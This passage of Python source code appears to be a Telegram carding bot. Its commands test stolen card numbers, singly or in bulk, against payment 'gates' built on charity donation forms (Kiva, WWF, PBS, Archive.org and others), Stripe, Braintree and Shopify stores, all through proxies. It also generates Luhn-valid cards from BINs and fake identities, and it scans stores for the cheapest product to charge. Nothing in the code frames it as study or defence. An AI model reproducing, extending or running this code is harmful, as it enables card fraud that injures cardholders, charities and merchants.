    await mass_with_gateway(update, context, gateway_fn=kiva_charge_check, gateway_name='Kiva/Braintree')


async def mass_archive_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=archive_charge_check, gateway_name='Archive.org/Braintree')


async def mass_wwf_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=wwf_charge_check, gateway_name='WWF/Stripe')


async def mass_chop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=chop_charge_check, gateway_name='CHOP/Stripe')


async def mass_pbs_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=pbs_charge_check, gateway_name='PBS/Stripe')


async def mass_bt_multi_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=bt_multi_auth_check, gateway_name='BT Multi-Auth')


async def mass_stripe_multi_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=stripe_multi_auth_check, gateway_name='Stripe Multi-Auth')


async def pariyatti_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Pariyatti AUTH gate - Stripe Payment Method creation"""
    if not context.args:
        await update.message.reply_text("Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text("Checking with Pariyatti Auth gate...\n" + get_proxy_status_emoji())
    
    start_time = time.time()
    result, proxy_ok = await call_gateway_with_timeout(pariyatti_auth_check, card_num, card_mon, card_yer, card_cvc, timeout=30, proxy=PROXY, gateway_name='pariyatti_auth')
    elapsed_sec = round(time.time() - start_time, 2)
    
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(k in result.upper() for k in ["APPROVED", "CCN", "LIVE", "PM_"]):
            status = ApprovalStatus.APPROVED
        elif "CVV" in result.upper():
            status = ApprovalStatus.CVV_ISSUE
    
    bank_name, country = lookup_bin_info(card_num)
    
    formatted_response = await format_and_cache_response(
        gateway_name="Pariyatti Auth",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=elapsed_sec,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def stripe_20_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking with Stripe $20 gateway...\n{get_proxy_status_emoji()}")
    result, proxy_ok = await call_gateway_with_timeout(stripe_20_check, card_num, card_mon, card_yer, card_cvc, timeout=22, proxy=PROXY, gateway_name='stripe_20')
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="Stripe $20",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=0.5,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    response_text = formatted_response
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def mass_stripe_20_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await mass_with_gateway(update, context, gateway_fn=stripe_20_check, gateway_name='Stripe $20')


# ============= PHASE 1 NEW GATEWAY COMMANDS =============

async def stripe_epicalarc_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stripe_epicalarc command - Stripe Auth via Epicalarc.com"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking with Stripe Auth (Epicalarc)...\n{get_proxy_status_emoji()}")
    result, proxy_ok = await call_gateway_with_timeout(stripe_auth_epicalarc_check, card_num, card_mon, card_yer, card_cvc, timeout=22, proxy=PROXY, gateway_name='stripe_epicalarc')
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Lookup BIN info
    bank_name, country = lookup_bin_info(card_num)
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="Stripe Auth (Epicalarc)",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=0.5,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok,
        bank_name=bank_name,
        country=country
    )
    response_text = formatted_response
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def mass_stripe_epicalarc_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mass_stripe_epicalarc command"""
    await mass_with_gateway(update, context, gateway_fn=stripe_auth_epicalarc_check, gateway_name='Stripe Epicalarc')


# ============= NEW MERCHANT GATES (Fast API calls with real donation forms) =============

async def stripe_merchant_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /sma command - Stripe Merchant Auth (fast $0 auth via real PK keys)"""
    raw_text = update.message.text
    for prefix in ['/sma ', '/stripe_merchant_auth ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, stripe_merchant_auth_check, "Stripe Merchant Auth", "stripe_merchant_auth")


async def mass_stripe_merchant_auth_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /msma command - Mass Stripe Merchant Auth"""
    await mass_with_gateway(update, context, gateway_fn=stripe_merchant_auth_check, gateway_name='Stripe Merchant Auth')


async def stripe_merchant_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /smc command - Stripe Merchant Charge ($0.50 via real donation forms)"""
    raw_text = update.message.text
    for prefix in ['/smc ', '/stripe_merchant_charge ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, stripe_merchant_charge_check, "Stripe Merchant Charge", "stripe_merchant_charge")


async def mass_stripe_merchant_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /msmc command - Mass Stripe Merchant Charge"""
    await mass_with_gateway(update, context, gateway_fn=stripe_merchant_charge_check, gateway_name='Stripe Merchant Charge')


async def shopify_nano_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /shopify_nano command - Shopify via Nanoscc API - supports single or batch (up to 25)"""
    raw_text = update.message.text
    for prefix in ['/sn ', '/shopify_nano ', '/shopify ']:
        if raw_text.lower().startswith(prefix):
            raw_text = raw_text[len(prefix):].strip()
            break
    else:
        if '\n' in raw_text:
            raw_text = raw_text.split('\n', 1)[1].strip()
        elif context.args:
            raw_text = ' '.join(context.args)
        else:
            raw_text = ''
    
    await process_cards_with_gateway(update, raw_text, shopify_nano_check, "Shopify", "shopify")


async def shopify_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /shc command - Shopify Charge (full checkout)"""
    if not context.args:
        await update.message.reply_text("Usage: <code>/shc CARD|MM|YY|CVV</code>", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text(f"Checking with Shopify Charge...\n{get_proxy_status_emoji()}")
    
    shopify_site = shopify_check_from_file()
    result, proxy_ok = await asyncio.to_thread(
        shopify_nano_check, card_num, card_mon, card_yer, card_cvc, shopify_site, PROXY
    )
    
    status = ApprovalStatus.DECLINED
    if result:
        if "charged" in result.lower():
            status = ApprovalStatus.APPROVED
        elif "approved" in result.lower() or "success" in result.lower():
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    bank_name, country = lookup_bin_info(card_num)
    formatted_response = await format_and_cache_response(
        gateway_name="Shopify Charge",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=1.0,
        security_type=detect_security_type(result),
        vbv_status="Unknown",
        proxy_alive=proxy_ok == "Yes",
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def mass_shopify_charge_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mshc command - Shopify Charge batch"""
    def shopify_charge_wrapper(n, m, y, c, proxy=None):
        site = shopify_check_from_file()
        return shopify_nano_check(n, m, y, c, site, proxy)
    
    await mass_with_gateway(update, context, gateway_fn=shopify_charge_wrapper, gateway_name='Shopify Charge')


async def mass_shopify_nano_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mass_shopify_nano command"""
    await mass_with_gateway(update, context, gateway_fn=lambda n, m, y, c, proxy=None: shopify_nano_check(n, m, y, c, shopify_check_from_file(), proxy), gateway_name='Shopify Nano')


async def shopify_health_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /shopify_health command - advanced store checker"""
    site = context.args[0].strip() if context.args else get_next_shopify_site()
    await update.message.reply_text(f"⏳ Checking Shopify store health...\n🏪 {site}")

    stats = advanced_shopify_health(site)
    html_ok = stats.get('html_ok')
    products_ok = stats.get('products_ok')
    status_code = stats.get('status_code')

    if html_ok and products_ok:
        mark_store_working(site)
        verdict = "✅ Store looks healthy (HTML + products)"
    elif html_ok:
        mark_store_failure(site)
        verdict = "⚠️ HTML OK but products missing"
    else:
        mark_store_failure(site)
        verdict = "❌ Store not responding correctly"

    msg = (
        f"🏪 <b>Store:</b> {site}\n"
        f"📄 HTML reachable: {'Yes' if html_ok else 'No'} (status {status_code})\n"
        f"🛒 products.json: {'Yes' if products_ok else 'No'}\n"
        f"📊 Verdict: {verdict}"
    )
    await update.message.reply_text(msg, parse_mode='HTML')


async def braintree_api_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /braintree_api command - Direct Braintree API"""
    if not context.args:
        await update.message.reply_text("❌ Please provide a card in format: CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_input = context.args[0]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("❌ Invalid format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()[-2:]
    card_cvc = parts[3].strip()
    processing = await update.message.reply_text(f"⏳ Checking with Braintree API...\n{get_proxy_status_emoji()}")
    result, proxy_ok = await call_gateway_with_timeout(braintree_auth_api_check, card_num, card_mon, card_yer, card_cvc, timeout=22, proxy=PROXY, gateway_name='braintree_api')
    
    # Map response to standardized status
    status = ApprovalStatus.DECLINED
    if result and "Error" not in result:
        if any(keyword in result.lower() for keyword in ["charged", "approved", "success", "accesstoken", "cartid"]):
            status = ApprovalStatus.APPROVED
        elif "cvv" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "insufficient" in result.lower():
            status = ApprovalStatus.INSUFFICIENT_FUNDS
    
    # Format response
    formatted_response = await format_and_cache_response(
        gateway_name="Braintree API",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=0.5,
        security_type=detect_security_type(result),
        vbv_status="Successful" if status == ApprovalStatus.APPROVED else "Unknown",
        proxy_alive=proxy_ok
    ,
        bank_name="Unknown",
        country="Unknown"
    )
    response_text = formatted_response
    
    await processing.edit_text(response_text, parse_mode='HTML')


async def mass_braintree_api_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mass_braintree_api command"""
    await mass_with_gateway(update, context, gateway_fn=braintree_auth_api_check, gateway_name='Braintree API')


async def shopify_auto_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /sho command - Auto Shopify gate (works with any Shopify URL)"""
    if not context.args or len(context.args) < 2:
        await update.message.reply_text(
            "<b>Auto Shopify Gate</b>\n\n"
            "Usage: <code>/sho URL CARD|MM|YY|CVV</code>\n\n"
            "Example:\n<code>/sho mystore.com 4242424242424242|12|25|123</code>",
            parse_mode='HTML'
        )
        return
    
    shopify_url = context.args[0]
    card_input = context.args[1]
    parts = card_input.split('|')
    if len(parts) != 4:
        await update.message.reply_text("Invalid card format! Use CARD|MM|YY|CVV", parse_mode='HTML')
        return
    
    card_num = parts[0].strip()
    card_mon = parts[1].strip()
    card_yer = parts[2].strip()
    card_cvc = parts[3].strip()
    
    processing = await update.message.reply_text(f"Checking on {shopify_url}...\n{get_proxy_status_emoji()}")
    
    result, proxy_ok = await shopify_auto_check(shopify_url, card_num, card_mon, card_yer, card_cvc, proxy=PROXY)
    
    status = ApprovalStatus.DECLINED
    if result:
        if "charged" in result.lower():
            status = ApprovalStatus.APPROVED
        elif "ccn live" in result.lower() or "cvv" in result.lower() or "insufficient" in result.lower():
            status = ApprovalStatus.CVV_ISSUE
        elif "approved" in result.lower():
            status = ApprovalStatus.APPROVED
    
    bank_name, country = lookup_bin_info(card_num)
    formatted_response = await format_and_cache_response(
        gateway_name=f"Shopify Auto ({shopify_url[:20]}...)" if len(shopify_url) > 20 else f"Shopify Auto ({shopify_url})",
        card_input=card_input,
        status=status,
        message=result,
        elapsed_sec=1.0,
        security_type=detect_security_type(result),
        vbv_status="Unknown",
        proxy_alive=proxy_ok == "Yes",
        bank_name=bank_name,
        country=country
    )
    await processing.edit_text(formatted_response, parse_mode='HTML')


async def gen_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /gen command - Generate Luhn-valid cards from BIN"""
    if not context.args:
        await update.message.reply_text(
            "<b>Card Generator</b>\n\n"
            "Usage: <code>/gen BIN [amount]</code>\n\n"
            "Examples:\n"
            "<code>/gen 414720</code> - Generate 10 cards\n"
            "<code>/gen 414720xxxxxxxxxx 25</code> - Generate 25 cards\n"
            "<code>/gen 414720|12|xx|xxx 10</code> - With month fixed",
            parse_mode='HTML'
        )
        return
    
    bin_input = context.args[0]
    amount = 10
    if len(context.args) > 1 and context.args[1].isdigit():
        amount = min(int(context.args[1]), 100)
    
    parts = bin_input.split('|')
    bin_pattern = parts[0].replace("-", "").replace(" ", "").ljust(16, 'x')
    mes = parts[1] if len(parts) > 1 else None
    ano = parts[2] if len(parts) > 2 else None
    cvv = parts[3] if len(parts) > 3 else None
    
    processing = await update.message.reply_text("Generating cards...")
    
    bin_info = await asyncio.to_thread(lookup_bin, bin_pattern[:6])
    brand = bin_info['brand'] if bin_info else ""
    
    cards = generate_cards(bin_pattern, mes, ano, cvv, amount, brand)
    
    if amount > 10:
        cards_text = '\n'.join(cards)
        filename = f"/tmp/gen_{update.message.from_user.id}_{amount}.txt"
        with open(filename, 'w') as f:
            f.write(cards_text)
        
        await processing.delete()
        await update.message.reply_document(
            document=open(filename, 'rb'),
            filename=f"{bin_pattern[:6]}_{amount}_cards.txt",
            caption=format_gen_response(cards, bin_info, bin_pattern, amount),
            parse_mode='HTML'
        )
        import os
        os.remove(filename)
    else:
        response = format_gen_response(cards, bin_info, bin_pattern, amount)
        await processing.edit_text(response, parse_mode='HTML')


async def fake_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /fake command - Generate fake identity"""
    country_code = context.args[0].lower() if context.args else "us"
    
    processing = await update.message.reply_text("Generating fake identity...")
    
    identity = await asyncio.to_thread(generate_fake_identity, country_code)
    response = format_fake_response(identity, country_code)
    
    await processing.edit_text(response, parse_mode='HTML')


async def chatgpt_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /cg command - Chat with ChatGPT"""
    if not context.args:
        await update.message.reply_text(
            "<b>ChatGPT</b>\n\n"
            "Usage: <code>/cg your question here</code>\n\n"
            "Example: <code>/cg What is the capital of France?</code>",
            parse_mode='HTML'
        )
        return
    
    prompt = ' '.join(context.args)
    processing = await update.message.reply_text("Thinking...")
    
    try:
        import urllib.parse
        encoded_prompt = urllib.parse.quote(prompt)
        api_url = f"https://api-chatgpt4.eternalowner06.workers.dev/?prompt={encoded_prompt}"
        
        async with httpx.AsyncClient(timeout=60.0) as client:
            response = await client.get(api_url)
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    if isinstance(data, dict):
                        answer = data.get('response', data.get('answer', data.get('message', str(data))))
                    else:
                        answer = str(data)
                except:
                    answer = response.text
                
                if len(answer) > 4000:
                    answer = answer[:4000] + "..."
                
                await processing.edit_text(
                    f"<b>ChatGPT</b>\n\n"
                    f"<b>Q:</b> <i>{prompt[:200]}{'...' if len(prompt) > 200 else ''}</i>\n\n"
                    f"<b>A:</b> {answer}",
                    parse_mode='HTML'
                )
            else:
                await processing.edit_text(
                    f"API Error: {response.status_code}\n\nTry again later.",
                    parse_mode='HTML'
                )
    except httpx.TimeoutException:
        await processing.edit_text("Request timed out. Please try again.", parse_mode='HTML')
    except Exception as e:
        await processing.edit_text(f"Error: {str(e)[:200]}", parse_mode='HTML')


async def blackbox_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /bb command - Chat with Blackbox AI"""
    if not context.args:
        await update.message.reply_text(
            "<b>Blackbox AI</b>\n\n"
            "Usage: <code>/bb your question here</code>\n\n"
            "Example: <code>/bb How do I fix this Python error?</code>",
            parse_mode='HTML'
        )
        return
    
    prompt = ' '.join(context.args)
    processing = await update.message.reply_text("Thinking...")
    
    try:
        blackbox_api_key = os.environ.get('BLACKBOX_API_KEY', '')
        if not blackbox_api_key:
            await processing.edit_text("Blackbox API key not configured.", parse_mode='HTML')
            return
        
        headers = {
            'Authorization': f'Bearer {blackbox_api_key}',
            'Content-Type': 'application/json'
        }
        
        payload = {
            'messages': [{'role': 'user', 'content': prompt}],
            'model': 'blackboxai'
        }
        
        async with httpx.AsyncClient(timeout=60.0) as client:
            response = await client.post(
                'https://api.blackbox.ai/api/chat',
                headers=headers,
                json=payload
            )
            
            if response.status_code == 200:
                try:
                    data = response.json()
                    if isinstance(data, dict):
                        answer = data.get('response', data.get('choices', [{}])[0].get('message', {}).get('content', str(data)))
                    else:
                        answer = str(data)
                except:
                    answer = response.text
                
                if len(answer) > 4000:
                    answer = answer[:4000] + "..."
                
                await processing.edit_text(
                    f"<b>Blackbox AI</b>\n\n"
                    f"<b>Q:</b> <i>{prompt[:200]}{'...' if len(prompt) > 200 else ''}</i>\n\n"
                    f"<b>A:</b> {answer}",
                    parse_mode='HTML'
                )
            else:
                await processing.edit_text(
                    f"API Error: {response.status_code}\n\nTry again later.",
                    parse_mode='HTML'
                )
    except httpx.TimeoutException:
        await processing.edit_text("Request timed out. Please try again.", parse_mode='HTML')
    except Exception as e:
        await processing.edit_text(f"Error: {str(e)[:200]}", parse_mode='HTML')


async def addstore_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /addstore command - Add a Shopify store and scan for products"""
    if not context.args:
        await update.message.reply_text(
            "<b>Add Shopify Store</b>\n\n"
            "Usage: <code>/addstore URL</code>\n\n"
            "Example: <code>/addstore mystore.myshopify.com</code>",
            parse_mode='HTML'
        )
        return
    
    url = context.args[0]
    processing = await update.message.reply_text("Adding store and scanning for products...")
    
    success, message = await asyncio.to_thread(add_store, url)
    
    if not success:
        if "Database not configured" in message:
            await processing.edit_text(
                f"Database not available. Scanning store directly...",
                parse_mode='HTML'
            )
            from tools.shopify_discovery import discover_store_products
            result = await discover_store_products(f"https://{url.replace('https://', '').replace('http://', '').split('/')[0]}", PROXY)
            if "error" in result:
                await processing.edit_text(f"Scan Error: {result['error']}", parse_mode='HTML')
            elif result.get("products"):
                products = result["products"]
                cheapest = min(products, key=lambda p: p["price"])
                await processing.edit_text(
                    f"<b>Store Scanned (not saved)</b>\n\n"
                    f"Products: {len(products)}\n"
                    f"Cheapest: ${cheapest['price']:.2f} - {cheapest['title'][:40]}\n\n"
                    f"Note: Database not available, store not persisted.",
                    parse_mode='HTML'
                )
            else:
                await processing.edit_text("No products found on this store.", parse_mode='HTML')
            return
        elif "already exists" in message:
            await processing.edit_text(f"Store already in database. Re-scanning for products...")
        else:
            await processing.edit_text(f"Failed: {message}", parse_mode='HTML')
            return
    else:
        await processing.edit_text(f"Added: {message}\n\nScanning for products...")
    
    from tools.shopify_discovery import discover_store_products
    from tools.shopify_db import update_store_products, mark_store_error, get_store_with_products
    
    store_data = await asyncio.to_thread(get_store_with_products, domain=url.replace("https://", "").replace("http://", "").split("/")[0])
    if not store_data:
        await processing.edit_text(f"Added store but could not find it in database.", parse_mode='HTML')
        return
    
    store_id = store_data["id"]
    store_url = store_data["url"]
    
    result = await discover_store_products(store_url, PROXY)
    
    if "error" in result:
        mark_store_error(store_id, result["error"])
        await processing.edit_text(
            f"Added: {store_data['domain']}\n"
            f"Scan Error: {result['error']}\n\n"
            f"Store is saved but may need manual verification.",
            parse_mode='HTML'
        )
        return
    
    products = result.get("products", [])
    if not products:
        mark_store_error(store_id, "No available products found")
        await processing.edit_text(
            f"Added: {store_data['domain']}\n"
            f"No products found on this store.\n\n"
            f"The store may be empty or restricted.",
            parse_mode='HTML'
        )
        return
    
    update_store_products(
        store_id,
        products,
        storefront_token=result.get("storefront_token"),
        currency=result.get("currency"),
        country=result.get("country"),
    )
    
    cheapest = min(products, key=lambda p: p["price"])
    
    await processing.edit_text(
        f"<b>Store Added Successfully</b>\n\n"
        f"Domain: {store_data['domain']}\n"
        f"Products: {len(products)} found\n"
        f"Cheapest: ${cheapest['price']:.2f} - {cheapest['title'][:40]}\n"
        f"Currency: {result.get('currency', 'USD')}\n\n"
        f"Store is ready for /sn (auth) and /shc (charge)!",
        parse_mode='HTML'
    )


async def delstore_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /delstore command - Remove a store from the database"""
    if not context.args:
        await update.message.reply_text(
            "<b>Delete Shopify Store</b>\n\n"
            "Usage: <code>/delstore ID</code> or <code>/delstore domain</code>\n\n"
            "Use /stores to see the list of stores.",
            parse_mode='HTML'
        )
        return
    
    identifier = context.args[0]
    success, message = await asyncio.to_thread(remove_store, identifier)
    
    if success:
        await update.message.reply_text(f"Removed: {message}", parse_mode='HTML')
    else:
        await update.message.reply_text(f"Error: {message}", parse_mode='HTML')


async def stores_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stores command - List all stores"""
    processing = await update.message.reply_text("Loading stores...")
    
    stores = await asyncio.to_thread(list_stores)
    stats = await asyncio.to_thread(count_stores)
    
    if not stores:
        await processing.edit_text(
            "<b>SHOPIFY STORES</b>\n\n"
            "No stores added yet.\n\n"
            "Use <code>/addstore URL</code> to add stores.",
            parse_mode='HTML'
        )
        return
    
    lines = []
    for store in stores[:20]:
        status_emoji = "✅" if store["status"] == "ready" else ("⏳" if store["status"] == "pending" else "❌")
        scan_time = store["last_scan"].strftime("%m/%d %H:%M") if store["last_scan"] else "Never"
        lines.append(f"{status_emoji} <b>{store['id']}</b>. {store['domain']} - {store['products']} products [{scan_time}]")
    
    msg = f"""<b>SHOPIFY STORES</b>

{chr(10).join(lines)}

<b>Stats:</b> {stats['ready']} ready, {stats['pending']} pending, {stats['error']} errors
<b>Total:</b> {stats['total']} stores

<code>/addstore URL</code> - Add store
<code>/delstore ID</code> - Remove store
<code>/scanstores</code> - Discover products"""
    
    await processing.edit_text(msg, parse_mode='HTML')


async def scanstores_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /scanstores command - Scan ALL pending stores for products (runs in background)"""
    from tools.shopify_db import count_stores
    
    user_id = update.message.from_user.id
    
    if user_id in background_store_tasks and not background_store_tasks[user_id]["task"].done():
        elapsed = time.time() - background_store_tasks[user_id]["started"]
        await update.message.reply_text(
            f"A store operation is already running ({background_store_tasks[user_id]['type']}).\n"
            f"Elapsed: {elapsed:.0f}s\n\n"
            f"Please wait or use /stopstores to cancel.",
            parse_mode='HTML'
        )
        return
    
    stats = await asyncio.to_thread(count_stores)
    pending = stats.get("pending", 0)
    
    if pending == 0:
        await update.message.reply_text("No pending stores to scan. Add stores with /addstores first.", parse_mode='HTML')
        return
    
    concurrency = 25 if pending > 100 else 15
    
    processing = await update.message.reply_text(
        f"<b>Scanning {pending} stores in background...</b>\n\n"
        f"Concurrency: {concurrency}\n"
        f"You can continue using the bot normally.\n\n"
        f"Use /stopstores to cancel if needed.",
        parse_mode='HTML'
    )
    
    async def background_scan_task():
        last_update = [0]
        start_time = time.time()
        
        async def progress_callback(current, total, domain, success):
            if current - last_update[0] >= 10 or current == total:
                last_update[0] = current
                elapsed = time.time() - start_time
                rate = current / elapsed if elapsed > 0 else 0
                eta = (total - current) / rate if rate > 0 else 0
                try:
                    await processing.edit_text(
                        f"<b>Scanning stores...</b>\n\n"
                        f"Progress: {current}/{total}\n"
                        f"Last: {domain} {'OK' if success else 'FAIL'}\n"
                        f"Speed: {rate:.1f}/s | ETA: {eta:.0f}s\n\n"
                        f"<i>You can use other commands!</i>",
                        parse_mode='HTML'
                    )
                except:
                    pass
        
        try:
            result = await scan_all_pending_stores(proxy=PROXY, concurrency=concurrency, progress_callback=progress_callback)
            
            total_time = time.time() - start_time
            await processing.edit_text(
                f"<b>SCAN COMPLETE</b>\n\n"
                f"Total: {result['total']}\n"
                f"Success: {result['success_count']}\n"
                f"Errors: {result['error_count']}\n"
                f"Time: {total_time:.1f}s\n\n"
                f"Use /stores to see results.",
                parse_mode='HTML'
            )
        finally:
            if user_id in background_store_tasks:
                del background_store_tasks[user_id]
    
    task = asyncio.create_task(background_scan_task())
    background_store_tasks[user_id] = {"task": task, "type": "scan", "started": time.time()}


async def stopstores_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /stopstores command - Cancel ongoing background store operation"""
    user_id = update.message.from_user.id
    
    if user_id not in background_store_tasks or background_store_tasks[user_id]["task"].done():
        await update.message.reply_text("No background store operation running.", parse_mode='HTML')
        return
    
    task_info = background_store_tasks[user_id]
    task_info["task"].cancel()
    
    try:
        await task_info["task"]
    except asyncio.CancelledError:
        pass
    
    del background_store_tasks[user_id]
    await update.message.reply_text(f"Cancelled {task_info['type']} operation.", parse_mode='HTML')


async def liststores_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /liststores command - List all stores with full product details (no truncation)"""
    processing = await update.message.reply_text("Loading full store list...")
    
    stores = await asyncio.to_thread(list_stores_full)
    stats = await asyncio.to_thread(count_stores)
    
    if not stores:
        await processing.edit_text(
            "<b>SHOPIFY STORES</b>\n\n"
            "No stores added yet.\n\n"
            "Use <code>/addstore URL</code> to add stores.",
            parse_mode='HTML'
        )
        return
    
    messages = []
    current_msg = "<b>SHOPIFY STORES - FULL LIST</b>\n\n"
    
    for store in stores:
        status_emoji = "✅" if store["status"] == "ready" else ("⏳" if store["status"] == "pending" else "❌")
        scan_time = store["last_scan"].strftime("%m/%d %H:%M") if store["last_scan"] else "Never"
        
        store_text = f"{status_emoji} <b>{store['id']}. {store['domain']}</b>\n"
        store_text += f"   Status: {store['status']} | Products: {store['product_count']}\n"
        store_text += f"   Currency: {store['currency']} | Country: {store['country'] or 'N/A'}\n"
        store_text += f"   Last Scan: {scan_time}\n"
        
        if store['cheapest_product']:
            p = store['cheapest_product']
            store_text += f"   <b>Selected Product:</b>\n"
            store_text += f"   {p['title'][:60]}{'...' if len(p.get('title', '')) > 60 else ''}\n"
            store_text += f"   Price: {p['price']} {p['currency']} | Variant: {p['variant_id']}\n"
        
        store_text += "\n"
        
        if len(current_msg) + len(store_text) > 3800:
            messages.append(current_msg)
            current_msg = store_text
        else:
            current_msg += store_text
    
    current_msg += f"\n<b>Stats:</b> {stats['ready']} ready, {stats['pending']} pending, {stats['error']} errors\n"
    current_msg += f"<b>Total:</b> {stats['total']} stores"
    messages.append(current_msg)
    
